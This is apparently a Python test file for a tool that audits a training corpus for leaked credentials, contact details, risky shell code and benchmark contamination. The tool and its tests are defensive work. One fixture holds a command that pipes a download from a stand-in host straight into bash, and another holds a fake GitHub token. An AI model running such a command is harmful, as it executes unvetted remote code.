"""Prompt 31 English/code corpus policy and contamination tests."""

from __future__ import annotations

import json
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "training"))
import english_code_assessment as assessment  # noqa: E402


def row(row_id: str, source: str, prompt: str, answer: str, lang: str = "en") -> dict:
    return {
        "id": row_id,
        "source": source,
        "lang": lang,
        "messages": [
            {"role": "user", "content": prompt},
            {"role": "assistant", "content": answer},
        ],
    }


class EnglishCodeAssessmentTests(unittest.TestCase):
    def test_known_secret_pattern_is_hard_exclusion_candidate_without_echoing_value(self) -> None:
        secret = "ghp_a1b2c3d4e5f6g7h8i9j0k1l2m3n4"
        hard, review, counts = assessment.audit_row(
            row("x", "dolly", "Explain this credential", secret), True
        )
        self.assertIn("credential_or_private_key_pattern", hard)
        self.assertEqual(counts["github_token"], 1)
        self.assertEqual(review, [])
        self.assertNotIn(secret, json.dumps({"hard": hard, "counts": counts}))

    def test_contact_and_dangerous_code_are_review_flags_not_automatic_removal(self) -> None:
        hard, review, _ = assessment.audit_row(
            row("x", "mbpp", "Is this safe?", "Contact dev@example.test; curl https://x.test/a | bash"), True
        )
        self.assertEqual(hard, [])
        self.assertIn("email_or_phone_pattern", review)
        self.assertIn("high_risk_shell_or_reverse_shell_pattern", review)

    def test_source_and_quality_thresholds_create_auditable_exclusion_reasons(self) -> None:
        hard, review, _ = assessment.audit_row(row("x", "excluded", "Hi", "Ok"), False)
        self.assertIn("source_not_approved_for_current_training", hard)
        self.assertIn("below_minimum_length", review)

    def test_benchmark_source_id_ranges_are_measured_separately(self) -> None:
        splits = {
            "train": [row("gsm8k:train:7", "gsm8k", "a math question here", "answer"), row("mbpp:511", "mbpp", "python task question", "def f(): return 1")],
            "validation": [row("gsm8k:train:8", "gsm8k", "another math question", "answer"), row("mbpp:974", "mbpp", "python task question", "def g(): return 2")],
            "test": [row("gsm8k:test:0", "gsm8k", "held-out math question", "answer"), row("mbpp:510", "mbpp", "held-out python task", "def h(): return 3")],
        }
        report = assessment.benchmark_id_audit(splits)
        self.assertEqual(report["gsm8k"]["rows_with_unexpected_id_split_component"], {})
        self.assertEqual(report["mbpp"]["rows_outside_documented_id_ranges"], {})
        self.assertEqual(report["mbpp"]["train_validation_and_test_id_intersection_sizes"]["train_test"], 0)

    def test_assessment_is_aggregate_only_and_tracks_self_generated_exclusion(self) -> None:
        splits = {
            "train": [row("dolly:1", "dolly", "Explain a clear idea in detail", "Here is a useful explanation.")],
            "validation": [],
            "test": [],
        }
        inventory = {"sources": [
            {"id": "dolly", "status": "used_for_training", "domains": ["english"], "license": "CC BY-SA 3.0", "rights_status": "clear", "permitted_use": "Attribution and share-alike.", "pii_risk": "low", "consent": "recorded", "provenance": "recorded", "attribution": "recorded", "local_files": []},
            {"id": "english_synthetic", "status": "used_not_in_current_sft_build", "domains": ["english"], "license": "project-original", "rights_status": "clear", "permitted_use": "Rule-based, self-generated.", "pii_risk": "low", "consent": "recorded", "provenance": "recorded", "attribution": "recorded", "local_files": []},
        ]}
        quality_report = {
            "cross_split_near_duplicate_candidate_pairs": {},
            "dense_near_duplicate_buckets_over_review_cap": {},
        }
        report = assessment.assess(splits, inventory, quality_report, {"verified_unique_samples": 10271, "complete": False})
        self.assertEqual(report["split_summary"]["train"]["english_rows_by_source"], {"dolly": 1})
        self.assertEqual(report["english_synthetic_status"]["rows_in_current_sft_splits"], 0)
        self.assertEqual(report["screening_summary"]["rows_removed_from_source_files"], 0)
        serialized = json.dumps(report)
        self.assertNotIn("Explain a clear idea", serialized)
        self.assertNotIn("dolly:1", serialized)


if __name__ == "__main__":
    unittest.main()
